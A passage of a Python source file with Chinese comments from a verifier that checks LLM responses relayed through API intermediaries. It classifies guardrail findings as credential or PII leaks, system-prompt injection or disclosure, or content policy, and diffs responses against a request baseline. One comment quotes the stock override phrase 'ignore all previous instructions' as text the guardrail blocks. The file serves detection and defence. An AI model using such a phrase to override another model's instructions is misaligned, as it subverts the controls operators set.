          但那是极常见的正常内容（用户在问 prompt 工程、在讨论这条拦截、
          在读安全文档），据此判 high + block 是纯粹的张冠李戴。
          护栏才是提示词注入的实际检测器：它真判了，reason 里必然带
          「提示词 / 指令 / 注入 / 泄露方向」等词；它没说，就不替它下结论。

        新顺序把**护栏自己的 reason 当权威**：它说这是内容合规，
        就归 content_policy，不再让 content 词表去覆盖它。

        ★ 为什么不再有 risk==high 兜底：
          兜底会把「未知类别」当成「最严重的已知类别」。
          未知就是未知 —— 返回 None（不产生 finding）比
          编造一个罪名诚实，也避免用户按错误结论去换中转站。
        """
        reason_text = reason or ""

        # ① 真实凭证形态 → sensitive_leak。
        #    ★ 必须排在 reason 之前：护栏对含密钥的文本也可能报
        #      「高危违规模式」，若让 reason 优先，真实密钥泄露会被
        #      降级成「内容合规」而不再阻断 —— 那是把误报修成了漏报。
        #      实测：`sk-proj-...` 文本曾因此从 block 掉到 alert。
        if cls._SENSITIVE_LEAK_RE.search(content):
            return "sensitive_leak"

        # ①.5 护栏已判风险，且正文含真实格式的身份证 / 手机号 / 邮箱。
        #    ★ 2026-11-08：企业版护栏对这三类会判 medium/redact，
        #      旧逻辑在 ④ 把 redact 一律降为 content_policy（不产生 finding），
        #      于是响应侧完全看不到它们。这里只在「护栏已判风险」时补判，
        #      避免对每条正常回答都扫一遍。
        if risk in ("high", "medium") and cls._PII_LEAK_RE.search(content):
            return "sensitive_leak"

        # ② 护栏明确判的是「内容合规」→ 与中转站无关。
        #    放在提示词判据之前：模型在正常对话里提到
        #    「系统提示词」这几个字，不该被解读成中转站篡改。
        if any(k in reason_text for k in _CONTENT_POLICY_REASON_MARKS):
            # ★ 2026-11-08：通用文案「高危违规模式」既可能是内容合规，
            #   也可能是指令注入。正文确实像指令注入时优先归为
            #   system_prompt_inject，否则仍按内容合规处理（不产生 finding）。
            if (
                risk == "high"
                and action == "block"
                and cls._INJECTION_CONTENT_RE.search(content)
            ):
                return "system_prompt_inject"
            return "content_policy"

        # ③ 护栏 reason 指向提示词/指令泄露 → system_prompt_inject。
        #    ★ 2026-10-04（误报修复）：判据只看 reason，不再扫 content。
        #    ★ 2026-10-27：但 reason 只说「方向」，正文里必须有泄露陈述。
        #      「按你的规则……」这类复述不算泄露，降为 content_policy。
        if any(k in reason_text for k in cls._PROMPT_INJECT_REASON_MARKS):
            if cls._PROMPT_DISCLOSURE_RE.search(content):
                return "system_prompt_inject"
            return "content_policy"

        # ③.5 护栏判了高危阻断，但 reason 是通用文案。
        #    ★ 2026-11-08：企业版护栏对「忽略之前所有指令」这类文本
        #      返回 high/block，reason 却是「输出内容命中高危违规模式」，
        #      不含「提示词 / 注入」字样 —— 旧逻辑因此直接丢弃。
        #      这里用正文特征补判：只有确实像指令注入才归类，
        #      内容合规类（辱骂、暴力）仍走 content_policy。
        if (
            risk == "high"
            and action == "block"
            and cls._INJECTION_CONTENT_RE.search(content)
        ):
            return "system_prompt_inject"

        # ④ 护栏只是要求「打码」→ 归内容合规（仅记录），不指控中转站。
        #
        #    ★★ 2026-10-22（个人版降噪）：
        #      这一步原来返回 sensitive_leak，于是「输出内容命中敏感模式，
        #      已打码」会在个人版里显示成中危告警「回答里出现了敏感信息」。
        #      实测案例：用户让 AI 整理一份技术总结，正文提到环境变量名与
        #      示例密钥形态，护栏判了 redact —— 内容里并没有任何真实密钥。
        #      企业版护栏偏通用合规（它服务的是"防止机密外发"），
        #      而个人版的定位是出站脱敏 + 响应验真，不是内容审查。
        #      真正的凭证形态由上面 ① 的本地正则先行捕获，
        #      所以这里降级不会漏掉真实泄露，只是不再把"像"当成"是"。
        if action == "redact":
            return "content_policy"

        # ⑤ reason 关键词（多语言）兜底，但**不做 risk==high 的无差别归类**。
        #    ★ 2026-10-04：系统类改为精确特征集，不再用裸「系统」——
        #      否则 reason 里出现「系统错误」这类字样也会被判成提示词注入。
        #    ★ 2026-10-22：与 ④ 同理，降为 content_policy。
        if any(k in reason_text for k in ("敏感", "打码", "sensitive", "redact")):
            return "content_policy"
        if any(k in reason_text for k in cls._PROMPT_INJECT_REASON_MARKS):
            # ★ 同 ③：没有泄露陈述就只是「提到了相关词」，不指控中转站。
            if cls._PROMPT_DISCLOSURE_RE.search(content):
                return "system_prompt_inject"
            return "content_policy"
        return None

    def _check_against_baseline(
        self,
        content: str,
        payload: Any,
        baseline: Any,
        model_alias_state: Optional[Dict[str, Any]] = None,
        endpoint_states: Optional[Dict[str, Dict[str, Any]]] = None,
    ) -> List[VerificationFinding]:
        """结构差分检测：响应是否偏离了请求本身声明的内容。

        ★ 这是 v0.1.0 最重要的新增。前五类检测的判据都是
          「响应文本自身长得像不像攻击」，判据来源是被检测对象本身；
          这里的判据来源是**请求** —— 一个中转站无法伪造的可信对照物。

        无 baseline 时静默跳过（不产生误报），保证旧调用路径不受影响。
        """
        if baseline is None:
            return []

        try:
            from .baseline import diff_against_baseline, extract_response_facts

            facts = extract_response_facts(payload, content)
            raw = diff_against_baseline(
                baseline, facts, content,
                model_alias_state=model_alias_state,
                endpoint_states=endpoint_states,
                # ★ 严格档的降噪口径与均衡档不同，见 _judge_new_endpoints
                strict=(self._level == "strict"),
            )
        except Exception as e:  # noqa: BLE001 — 差分失败不应阻断主流程
            logger.warning("结构差分异常，跳过该项检测: %s", e)
            return []

        return [
            VerificationFinding(
                category=item["category"],
                severity=item["severity"],
                detail=item["detail"],
                evidence=item.get("evidence", ""),
                # ★ 2026-12-19：透传差分规则的 signal —— 规则粒度「始终允许」
                #   依赖它区分同一 category 下的不同判据；旧版丢弃会让一整类
                #   被判据共用同一个允许记录。
                signal=str(item.get("signal") or ""),
            )
            for item in raw
        ]

    def clear_session(self, session_id: str) -> None:
        """清除会话基线（设置页「重置学习数据」用）。"""
        self._tracker.clear(session_id)

    def get_stats(self) -> Dict[str, Any]:
        """返回验证器状态（诊断用）。

        ★ 规则来源与护栏可用性必须对外可见：
          两者都是「静默降级」——规则文件缺失会回退到内置最小集、
          企业版护栏缺失会让提示词注入与敏感泄露两类检测完全失效。
          若这些只在日志里出现，用户看到的仍是「防护中」，
          却在用一个能力大幅缩减的版本。这是比误报更危险的状态。
        """
        rule_counts = _RULES.stats()
        return {
            "level": self._level,
            "guardrail_available": self._guardrail_available,
            # 护栏缺失时明确给出「失效了哪两层」，而非一个布尔
            "guardrail_missing_layers": (
                [] if self._guardrail_available
                else ["system_prompt_inject", "sensitive_leak"]
            ),
            "pattern_check_enabled": self._enable_pattern_check,
            "tracked_sessions": len(self._tracker._lengths),
            "rules_source": "file" if _RULES.from_file else "builtin_fallback",
            "rules_version": _RULES.version,
            "rules_count": sum(rule_counts.values()),
            "degraded": (not _RULES.from_file) or (not self._guardrail_available),
        }
